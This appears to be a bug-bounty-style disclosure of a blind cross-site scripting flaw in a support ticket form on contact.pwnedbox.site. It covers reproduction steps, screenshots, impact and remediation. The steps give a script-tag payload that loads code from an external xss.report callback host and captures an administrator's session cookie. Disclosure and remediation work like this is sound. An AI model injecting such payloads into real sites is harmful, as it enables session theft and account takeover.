## Title
Blind XSS - ZAP-Hosting
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://contact.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the support ticket workflow at `https://contact.pwnedbox.site/`. A malicious ticket triggers JavaScript when it appears in the support admin panel at `https://contact.pwnedbox.site/index.php?view=admin`.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit `https://contact.pwnedbox.site/` and open the support ticket form using the contact icon.
2. Enter the following payload in **Your name**, **Subject**, and **Your message**:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Enter an email address, complete the CAPTCHA, and submit the ticket.
4. Sign in through `https://contact.pwnedbox.site/?view=admin_login` and open the admin panel.
5. Check the XSS reporting dashboard for a callback from `https://contact.pwnedbox.site/index.php?view=admin`. The callback details include the JavaScript-readable `PHPSESSID` cookie.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. Homepage showing the contact icon.

<img width="1920" height="966" alt="1" src="https://github.com/user-attachments/assets/62221312-7368-4351-8c48-a3b64b4347cc" />

2. Support ticket form containing the payload.

<img width="1920" height="970" alt="2" src="https://github.com/user-attachments/assets/0b59f31e-6031-4b81-a2e9-ecf41788e410" />

3. Admin login page.

<img width="1920" height="970" alt="3" src="https://github.com/user-attachments/assets/80872190-e1b0-43c2-bcc8-007193a2e73c" />

4. Support admin panel showing the submitted ticket.

<img width="1920" height="973" alt="4" src="https://github.com/user-attachments/assets/5b0d6bad-42f6-448f-af82-633a08a5000f" />

5. XSS reporting dashboard showing callbacks from the admin panel.

<img width="1920" height="972" alt="5" src="https://github.com/user-attachments/assets/db2bd4b3-70de-4175-8b06-d124e2b799ab" />

6. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="969" alt="6" src="https://github.com/user-attachments/assets/a12c2267-299c-4117-a185-99cd47d02e0d" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can execute JavaScript in an administrator's browser when the ticket appears in the admin panel. The script can access and transmit the JavaScript-readable session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to ticket data displayed in admin views.
2. Render untrusted input as text rather than HTML.
3. Set session cookies with `HttpOnly`, `Secure`, and an appropriate `SameSite` attribute.
4. Implement a restrictive Content Security Policy to limit script execution.
